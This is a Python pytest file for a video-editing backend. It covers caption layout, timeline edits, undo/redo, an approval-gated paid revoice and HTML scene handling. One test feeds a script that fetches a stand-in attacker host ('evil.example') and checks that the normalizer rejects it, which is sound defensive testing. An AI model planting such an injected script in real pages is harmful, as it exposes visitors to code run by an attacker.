# -*- coding: utf-8 -*-
"""Turn-5 coverage: caption band, direct NLE edits, HTML motion and voice studio backend."""
from __future__ import annotations

import subprocess
import time
import wave
from io import BytesIO
from pathlib import Path
from types import SimpleNamespace

import pytest

import video_delivery as vdel
import video_html
import video_media
import video_minimax as mm
import video_studio as vs
import video_subtitles as vsub


@pytest.fixture(autouse=True)
def _isolated(tmp_path, monkeypatch):
    monkeypatch.setenv("KFW_VIDEO_DIR", str(tmp_path / "video"))
    monkeypatch.setenv("MINIMAX_API_KEY_CN", "test-cn-key")
    monkeypatch.setenv("MINIMAX_API_KEY_US", "test-us-key")
    for region in ("cn", "us"):
        mm.set_credential(region, "api", use_env=True)
    yield


def _wait_for(predicate, timeout=8.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if predicate(): return
        time.sleep(0.04)
    raise AssertionError("condition was not met before timeout")


def _tiny_video(path: Path, seconds: float = 2.0) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run([video_media.ffmpeg_exe(), "-hide_banner", "-loglevel", "error", "-y", "-f", "lavfi", "-i",
                    f"color=c=0x285f78:s=320x180:r=30:d={seconds}", "-f", "lavfi", "-i", f"sine=frequency=440:duration={seconds}",
                    "-c:v", "libx264", "-pix_fmt", "yuv420p", "-c:a", "aac", "-shortest", str(path)], check=True, capture_output=True)


def _tiny_audio(path: Path, seconds: float = 1.4) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run([video_media.ffmpeg_exe(), "-hide_banner", "-loglevel", "error", "-y", "-f", "lavfi", "-i",
                    f"sine=frequency=660:duration={seconds}", "-c:a", "pcm_s16le", str(path)], check=True, capture_output=True)


def test_default_caption_band_and_content_canvas():
    p = vs.create_project(template_id="builtin-edu-chinese", region="cn", lang="zh")
    assert p["layout"]["caption_band_pct"] == 20.0
    assert vs.content_canvas(p, width=1920, height=1080) == (1920, 864, 216)
    assert vs.content_canvas(p, width=1080, height=1920) == (1080, 1536, 384)
    q = dict(p); q["layout"] = {"caption_band_pct": 0}
    assert vs.content_canvas(q, width=1920, height=1080) == (1920, 1080, 0)


def test_subtitle_band_overlay_is_fully_inside_black_strip(tmp_path):
    cue = {"id": "c1", "start": 0.0, "end": 2.0, "texts": {"zh": "先看这个字。", "en": "Look at this character."}}
    png = tmp_path / "band.png"
    assert vsub.render_overlay_png(cue, vsub.presets()["clean"], "bilingual", "zh", 1920, 1080, png, band_pct=20)
    from PIL import Image
    im = Image.open(png).convert("RGBA")
    box = im.getbbox(); assert box and box[1] >= 864 and box[3] <= 1080
    # legacy mode still uses the bottom margin overlay without a band
    legacy = tmp_path / "legacy.png"
    assert vsub.render_overlay_png(cue, vsub.presets()["clean"], "bilingual", "zh", 1920, 1080, legacy)
    assert Image.open(legacy).getbbox() is not None


def test_enhanced_timeline_props_band_pixels_and_audio_filters(tmp_path):
    p = vs.create_project(template_id="builtin-edu-chinese", region="cn", lang="zh"); pid = p["id"]
    p = vs.set_project_format(pid, {"width": 480, "height": 270, "fps": 24})
    video = tmp_path / "clip.mp4"; audio = tmp_path / "voice.wav"; _tiny_video(video, 3.0); _tiny_audio(audio, 3.0)
    pv = vs.add_uploaded_asset(pid, kind="video", name="clip.mp4", data=video.read_bytes(), mime="video/mp4")["asset"]["id"]
    pa = vs.add_uploaded_asset(pid, kind="audio", name="voice.wav", data=audio.read_bytes(), mime="audio/wav")["asset"]["id"]
    p = vs.edit_project(pid, [
        {"op": "add_clip", "track_id": "video", "asset_id": pv, "start": 0, "duration": 2.0},
        {"op": "add_clip", "track_id": "voice", "asset_id": pa, "start": 0.2, "duration": 1.2},
        {"op": "add_clip", "track_id": "music", "asset_id": pa, "start": 0, "duration": 3.0},
    ], label="setup")
    clips = {c["name"]: c for t in p["timeline"]["tracks"] for c in t["clips"]}
    vclip = p["timeline"]["tracks"][0]["clips"][0]; voice = p["timeline"]["tracks"][2]["clips"][0]; music = p["timeline"]["tracks"][3]["clips"][0]
    p = vs.edit_project(pid, [
        {"op": "set_props", "clip_id": vclip["id"], "props": {"brightness": .08, "contrast": 1.1, "saturation": 1.2, "zoom": 1.15,
                                                               "pan_x": .2, "transition_in": "fade", "transition_out": "slide", "transition_dur": .3}},
        {"op": "set_props", "clip_id": voice["id"], "props": {"speed": 1.2, "pitch": 2, "fade_in": .2, "fade_out": .2, "muted": False}},
        {"op": "set_props", "clip_id": music["id"], "props": {"duck_under_voice": True}},
        {"op": "set_mix", "auto_duck": True, "normalize_loudness": True, "duck_gain": .15},
    ], label="enhance")
    assert p["layout"]["caption_band_pct"] == 20.0 and p["mix"]["auto_duck"] is True
    ex = vs.export_project(pid, {"name": "Turn-5 enhanced export"})["export"]
    assert ex["width"] == 480 and ex["height"] == 270 and ex["duration"] == 3.0
    path = vs.resolve_asset_path(pid, ex["id"])
    frame = tmp_path / "frame.png"
    subprocess.run([video_media.ffmpeg_exe(), "-hide_banner", "-loglevel", "error", "-y", "-ss", "1", "-i", str(path), "-frames:v", "1", str(frame)], check=True)
    from PIL import Image
    im = Image.open(frame).convert("RGB")
    # Subtitles are mandatory before export: the 20% caption band now contains rendered caption text.
    sub = vs.get_project(pid)["subtitles"]
    assert sub["enabled"] and sub["burn_in"] and sub["auto_generated"] and sub["cues"]
    band = [im.getpixel((x, y)) for y in range(217, 269) for x in range(20, 460)]
    assert max(max(px) for px in band) > 40  # bright caption glyphs on the band
    assert im.getpixel((240, 30)) != (0, 0, 0)


def test_new_editing_ops_tracks_redo_and_freeze(tmp_path):
    p = vs.create_project(template_id="builtin-edu-chinese", region="cn", lang="zh"); pid = p["id"]
    video = tmp_path / "clip.mp4"; _tiny_video(video, 3.0)
    aid = vs.add_uploaded_asset(pid, kind="video", name="clip.mp4", data=video.read_bytes(), mime="video/mp4")["asset"]["id"]
    p = vs.edit_project(pid, [{"op": "add_clip", "track_id": "video", "asset_id": aid, "start": 0, "duration": 1.0},
                              {"op": "add_clip", "track_id": "video", "asset_id": aid, "start": 3.0, "duration": 1.0}], label="setup")
    ids = [c["id"] for c in p["timeline"]["tracks"][0]["clips"]]
    p = vs.edit_project(pid, [{"op": "set_props", "clip_id": ids[0], "props": {"brightness": 9, "fade_in": -3, "zoom": 99, "pip": True,
                                                                              "pip_width_pct": 25, "transition_in": "wipe"}}, {"op": "freeze_frame", "clip_id": ids[0], "at": .5}], label="props")
    c = next(c for c in p["timeline"]["tracks"][0]["clips"] if c["id"] == ids[0])
    assert c["brightness"] == 1.0 and c["fade_in"] == 0.0 and c["zoom"] == 4.0 and c["pip"] is True and c["pip_width_pct"] == 25.0
    assert c["transition_in"] == "wipe" and c["freeze_at"] == .5
    p = vs.edit_project(pid, [{"op": "close_gaps", "track_id": "video"}], label="close gaps")
    assert [x["start"] for x in p["timeline"]["tracks"][0]["clips"]] == [0.0, 1.0]
    p = vs.edit_project(pid, [{"op": "set_track", "track_id": "video", "locked": True, "hidden": True, "name": "Main picture"}], label="track")
    assert p["timeline"]["tracks"][0]["name"] == "Main picture" and p["timeline"]["tracks"][0]["locked"] is True
    with pytest.raises(vs.VideoStudioError) as err:
        vs.edit_project(pid, [{"op": "move", "clip_id": ids[0], "start": 2.0}], label="blocked")
    assert "locked" in err.value.message.lower()
    p = vs.edit_project(pid, [{"op": "set_track", "track_id": "video", "locked": False}], label="unlock")
    p = vs.edit_project(pid, [{"op": "ripple_delete", "clip_id": ids[0]}], label="ripple delete")
    remaining = p["timeline"]["tracks"][0]["clips"]; assert len(remaining) == 1 and remaining[0]["start"] == 0.0
    # Undo then redo restores/removes the title overlay snapshot.
    p = vs.edit_project(pid, [{"op": "add_title", "start": .1, "duration": 1.0, "text": "Redo title"}], label="title")
    assert len(p["timeline"]["tracks"][1]["clips"]) == 1
    p = vs.undo_last(pid); assert len(p["timeline"]["tracks"][1]["clips"]) == 0
    p = vs.redo_last(pid); assert len(p["timeline"]["tracks"][1]["clips"]) == 1


def _wav_bytes(seconds=1.0, rate=24000):
    buf = BytesIO()
    with wave.open(buf, "wb") as w:
        w.setnchannels(1); w.setsampwidth(2); w.setframerate(rate); w.writeframes(b"\x00\x00" * int(rate * seconds))
    return buf.getvalue()


def test_revoice_card_is_costed_and_replaces_asset_only_after_approval(monkeypatch, tmp_path):
    p = vs.create_project(template_id="builtin-edu-chinese", region="cn", lang="zh"); pid = p["id"]
    audio = tmp_path / "old.wav"; _tiny_audio(audio, 2.0)
    old_id = vs.add_uploaded_asset(pid, kind="audio", name="old.wav", data=audio.read_bytes(), mime="audio/wav")["asset"]["id"]
    p = vs.edit_project(pid, [{"op": "add_clip", "track_id": "voice", "asset_id": old_id, "start": .5, "duration": 2.0}], label="voice")
    clip = p["timeline"]["tracks"][2]["clips"][0]; scene = p["plan"]["scenes"][0]; line = scene["lines"][0]
    cast = next(c for c in p["plan"]["cast"] if c["id"] == line["cast_id"])
    target_voice = "Chinese (Mandarin)_Gentleman"
    def attach(project):
        sc = project["plan"]["scenes"][0]; sc["lines"][0]["audio_asset_id"] = old_id; sc["lines"][0]["text"] = "一句话重新配音。"
        project["plan"]["cast"] = [{"id": c["id"], "name": c.get("name") or "narrator", "voice_id": c.get("voice_id")} for c in project["plan"]["cast"]]
    vs._mutate_project(pid, attach)
    prop = vs.create_proposal(pid, "revoice", {"clip_id": clip["id"], "scope": "clip", "voice_id": target_voice, "source": "test"})
    assert prop["kind"] == "revoice" and prop["status"] == "pending" and prop["cost"]["amount"] > 0
    assert prop["params"]["targets"][0]["text"] == "一句话重新配音。"
    calls = []
    def fake_tts(region, **kwargs):
        calls.append(kwargs); return {"audio": _wav_bytes(1.0), "usage_characters": 7, "trace_id": "t", "duration_ms": 1000}
    monkeypatch.setattr(mm, "synthesize_speech", fake_tts)
    assert vs.get_project(pid)["timeline"]["tracks"][2]["clips"][0]["asset_id"] == old_id  # not changed before approval
    p = vs.approve_proposal(pid, prop["id"])
    _wait_for(lambda: next(x for x in vs.get_project(pid)["proposals"] if x["id"] == prop["id"])["status"] == "succeeded")
    p = vs.get_project(pid); fresh = p["timeline"]["tracks"][2]["clips"][0]
    assert calls and calls[0]["voice_id"] == target_voice and calls[0]["text"] == "一句话重新配音。"
    assert fresh["asset_id"] != old_id and fresh["start"] == .5 and fresh["duration"] == 2.0
    new_asset = vs._asset_by_id(p, fresh["asset_id"]); assert new_asset["provenance"]["voice_id"] == target_voice and new_asset["provenance"]["via"] == "voice-change"
    assert p["plan"]["scenes"][0]["lines"][0]["audio_asset_id"] == fresh["asset_id"]


def test_html_normalization_safety_design_and_proposals(tmp_path):
    spec = video_html.normalize_spec({"title": "Data story", "beats": [
        {"kind": "kinetic", "text": "Fast. Clear.", "kicker": "Demo"},
        {"kind": "bars", "heading": "Share", "items": [{"label": "A", "value": 4, "display": "40%"}, {"label": "B", "value": 6}], "note": "local"},
        {"kind": "cards", "heading": "Three", "cards": [{"title": "One", "body": "a"}, {"title": "Two", "body": "b"}]},
    ]})
    assert [b["kind"] for b in spec["beats"]] == ["kinetic", "bars", "cards"]
    with pytest.raises(video_html.HtmlSceneError):
        video_html.normalize_spec({"beats": [{"kind": "nope"}]})
    with pytest.raises(video_html.HtmlSceneError):
        video_html.normalize_spec({"beats": [{"kind": "custom_html", "html": "<script>fetch('https://evil.example')</script>"}]})
    html = "<!doctype html><html><body><h1>Hi</h1><script>window.__timeline={seek(t){document.body.style.opacity=String(t)}};</script></body></html>"
    custom = video_html.normalize_spec({"beats": [{"kind": "custom_html", "html": html}]})
    doc = video_html.build_document(custom, video_html.normalize_design({"preset": "paper"}), width=320, height=180)
    assert custom["beats"][0]["kind"] == "custom_html" and "<h1>Hi</h1>" in doc and "__timeline" in doc
    renderer_src = (Path(video_html.__file__).parent / "video_web_render.cjs").read_text(encoding="utf-8").lower()
    assert "sandbox" in renderer_src and "route(" in renderer_src
    ds = video_html.normalize_design({"preset": "midnight", "font": "serif", "radius": 999}, default_preset="paper")
    assert ds["preset"] == "midnight" and ds["font"] == "serif" and 0 <= ds["radius"] <= 64
    p = vs.create_project(template_id="builtin-edu-chinese", region="cn", lang="zh"); pid = p["id"]
    plan = p["plan"]; plan["design_system"] = {"preset": "paper"}; s = plan["scenes"][0]; s["visual_mode"] = "html"; s["html"] = {"beats": [{"kind": "kinetic", "text": "Hello"}]}; s.pop("manim", None)
    p = vs.save_plan(pid, plan, "html plan"); assert p["plan"]["design_system"]["preset"] == "paper" and p["plan"]["scenes"][0]["visual_mode"] == "html"
    prop = vs.create_proposal(pid, "html", {"scene_id": p["plan"]["scenes"][0]["id"], "quality": "draft", "source": "test"})
    assert prop["kind"] == "html" and prop["status"] == "pending" and prop["cost"]["amount"] == 0 and prop["params"]["height"] == 576
    # HTML scenes are excluded from paid batches and counted in the quote.
    q = p["quote"]; assert q["html_scene_count"] == 1 and q["free_scene_count"] >= 1
